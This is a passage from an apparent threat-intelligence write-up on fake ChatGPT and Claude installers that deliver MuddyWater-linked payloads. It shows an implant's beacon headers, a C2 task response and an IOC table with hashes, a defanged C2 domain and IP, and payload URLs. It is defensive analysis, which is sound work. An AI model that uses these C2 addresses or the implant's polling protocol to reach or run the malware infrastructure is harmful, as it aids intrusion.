X-Hostname: Iohdbslo
User-Agent: Deno/2.8.3
Accept: */*
Accept-Language: *
Accept-Encoding: gzip,br
```

The C2 returned no new tasks:

```
{
  "tasks": [],
  "pollIntervalSec": 30,
  "autoSysInfoCollection": true,
  "isLiveEnabled": false
}
```

This indicates that no additional tasking was available at that moment, while the implant remained configured to continue polling the C2 every 30 seconds.

## IOC

| Type | Indicator | SHA256 | Description |
| --- | --- | --- | --- |
| File | `chatgpt.msi` | `2f5dd34f643ffce82ab932dfd2d8c7db386e5d5860f12124c65e40571ca149db` | MSI payload from the `chatgpt-trial` repository |
| File | `claude.msi` | `98d16c4f052322754cff7a537a0509f5ecd618557aa4c92a9f137177a304070a` | MSI payload from the `claude-free-plugin` repository |
| Domain | `lunarcanine[.]org` | N/A | C2 domain |
| IP | `65[.]87[.]7[.]227` | N/A | C2 IP address |
| URL | `hxxp[://]lunarcanine[.]org/38447a5436f52b59[.]js` | `fe668701412be2f1f4eea644e67135b67833bfc463c3df307c848e8f0d189867` | First-stage payload for `claude.msi` |
| URL | `hxxp[://]lunarcanine[.]org/cad6d12946d2b6d0[.]js` | `a812ac8b81c0f0e41ccf46c4174154a8c801e69894bfab0c88d4def259c1ca81` | First-stage payload for `chatgpt.msi` |
| URL | `hxxp[://]lunarcanine[.]org/082d0fe78e424a548cc2deb195a0b6d4[.]js` | `1723dfe46b8b45909ac8565be30a3cd3a2d8e7dfb738f20aa445718154869328` | Final-stage payload for the `chatgpt-trial` sample; associated with MuddyWater on VirusTotal |
| URL | `hxxp[://]lunarcanine[.]org/9673ac67e68a4e308fa5afd0b9e54ec6[.]js` | `d6f64fe15c17a222613eae71e89d72029e56fa1f308cace62642d6fe1357a329` | Final-stage payload for the `claude-free-plugin` sample; associated with MuddyWater on VirusTotal |

<figure>
<a href="/img/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddy-water-linked-payloads/16.webp"><img eleventy:ignore src="/img/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddy-water-linked-payloads/16.webp" alt="Two fake download offers hanging from hooks around a dinosaur." width="1672" height="941" loading="lazy" decoding="async"></a>
<figcaption>Generated with ChatGPT Images 2.0</figcaption>
</figure>

[Read the original article](https://posts.inthecyber.com/dindoor-is-back-fake-chatgpt-and-claude-installers-show-muddywater-linked-payloads-b3cd8d9e1827).
